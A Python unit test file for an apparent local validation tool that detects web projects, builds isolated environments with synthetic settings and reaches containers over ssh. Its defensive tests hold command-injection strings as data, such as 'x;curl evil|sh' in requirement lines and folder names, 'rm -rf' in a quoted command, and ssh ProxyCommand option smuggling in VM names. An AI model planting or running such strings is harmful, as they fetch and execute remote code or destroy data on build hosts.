"""Generic isolated environments: detection without running anything, synthetic settings, how environments are
reached (no shell injection through the registry), and the sign-up choice."""

import os
import shlex
import tempfile
import unittest

from aegis.local_validation import autoplan, envbuild
from aegis.local_validation.control import DOCKER_VM, vm_command


def write(root, rel, text):
    path = os.path.join(root, rel)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w") as f:
        f.write(text)


class Detect(unittest.TestCase):
    def test_fastapi_project_with_settings_migrations_and_postgres(self):
        with tempfile.TemporaryDirectory() as d:
            write(d, "backend/pyproject.toml", '[project]\nname="x"\nrequires-python=">=3.14"\ndependencies=["fastapi>=0.1", "psycopg[binary]"]\n')
            write(d, "backend/alembic.ini", "")
            write(d, "backend/app/main.py", "from fastapi import FastAPI\napp = FastAPI(title='x')\n")
            write(d, "backend/app/core/config.py", "class Settings(BaseSettings):\n    SECRET_KEY: str\n    DATABASE_URL: PostgresDsn\n"
                  "    FIRST_SUPERUSER: EmailStr\n    FIRST_SUPERUSER_PASSWORD: str\n    PORT: int = 1\n")
            write(d, ".env", "SECRET_KEY=real-looking")  # never read
            p = envbuild.detect(d)
        self.assertEqual((p["framework"], p["root"], p["entry"], p["database"], p["python_minor"]), ("fastapi", "backend", "app.main:app", "postgres", 14))
        self.assertTrue(p["alembic"])
        self.assertEqual([s["name"] for s in p["settings"]], ["SECRET_KEY", "DATABASE_URL", "FIRST_SUPERUSER", "FIRST_SUPERUSER_PASSWORD"])
        env, admin = envbuild.synthetic_settings(p["settings"], "postgres", "postgresql+psycopg://vulnix:x@127.0.0.1:5432/vx")
        self.assertEqual(env["DATABASE_URL"], "postgresql+psycopg://vulnix:x@127.0.0.1:5432/vx")
        self.assertEqual(admin["username"], env["FIRST_SUPERUSER"])
        self.assertEqual(admin["password"], env["FIRST_SUPERUSER_PASSWORD"])
        self.assertNotIn("real-looking", str(env))

    def test_flask_entry_and_unsupported_project(self):
        with tempfile.TemporaryDirectory() as d:
            write(d, "requirements.txt", "flask\n")
            write(d, "app.py", "from flask import Flask\nweb = Flask(__name__)\nif __name__ == '__main__':\n    web.run(debug=True)\n")
            p = envbuild.detect(d)
            self.assertEqual((p["framework"], p["entry"], p["root"]), ("flask", "app:web", ""))
        with tempfile.TemporaryDirectory() as d:
            write(d, "main.go", "package main")
            with self.assertRaises(envbuild.BuildError):
                envbuild.detect(d)


class Untrusted(unittest.TestCase):
    def test_only_index_packages_are_fetched(self):
        ok = ["flask==2.2.2", "connexion[swagger-ui]==2.14.2", "fastapi[standard]>=0.1,<1.0", "swagger-ui-bundle"]
        bad = ["-e .", ".", "file:../x", "pkg @ file:///x", "--extra-index-url http://x", "x;curl evil|sh"]
        self.assertTrue(all(envbuild.REQUIREMENT.match(x) for x in ok))
        self.assertFalse(any(envbuild.REQUIREMENT.match(x) and "|" not in x and "@" not in x for x in bad[:5]))

    def test_folder_names_from_the_code_never_reach_a_shell(self):
        with tempfile.TemporaryDirectory() as d:
            write(d, "x;curl evil|sh;/requirements.txt", "flask\n")
            write(d, "x;curl evil|sh;/app.py", "from flask import Flask\nweb = Flask(__name__)\nif __name__ == '__main__':\n    web.run()\n")
            with self.assertRaises(envbuild.BuildError):
                envbuild.build(d, "vm-none", "slot", 8000, {}, "p/")
        self.assertIsNone(envbuild.SAFE_PREFIX.match("a;b/"))


class Reach(unittest.TestCase):
    def test_container_on_another_machine_is_reached_with_quoted_arguments(self):
        cmd = vm_command("docker/saiteku/100.122.21.99/vx-app", "echo $HOME; rm -rf /tmp/x")
        self.assertEqual(cmd[:5], ["ssh", "-o", "BatchMode=yes", "-o", "ConnectTimeout=10"])
        self.assertEqual(shlex.split(cmd[-1]), ["docker", "exec", "-i", "vx-app", "bash", "-lc", "echo $HOME; rm -rf /tmp/x"])
        self.assertEqual(vm_command("vulnix-env", "true")[:3], ["limactl", "shell", "vulnix-env"])

    def test_registry_vm_names_cannot_smuggle_options_or_commands(self):
        for bad in ("docker/x/host;rm/vx-a", "docker/-oProxyCommand=x/h/vx-a", "docker/u/h/notvx", "docker/u/h/vx-a b"):
            self.assertIsNone(DOCKER_VM.match(bad), bad)


class SignUp(unittest.TestCase):
    def test_explicit_signup_is_preferred_over_an_admin_create_user(self):
        spec = {"paths": {"/api/users/": {"post": {"requestBody": {"content": {"application/json": {"schema": {"type": "object", "properties": {"email": {"type": "string"}}}}}}}},
                          "/api/users/signup": {"post": {"requestBody": {"content": {"application/json": {"schema": {"type": "object", "properties": {"email": {"type": "string"}}}}}}}}}}
        calls = []
        orig = autoplan._call
        autoplan._call = lambda url, *a, **k: (calls.append(url), (400, {}, {}))[1]
        try:
            autoplan.app_accounts(spec, "http://127.0.0.1:9", "n")
        finally:
            autoplan._call = orig
        self.assertTrue(calls and calls[0].endswith("/api/users/signup"))


if __name__ == "__main__":
    unittest.main()
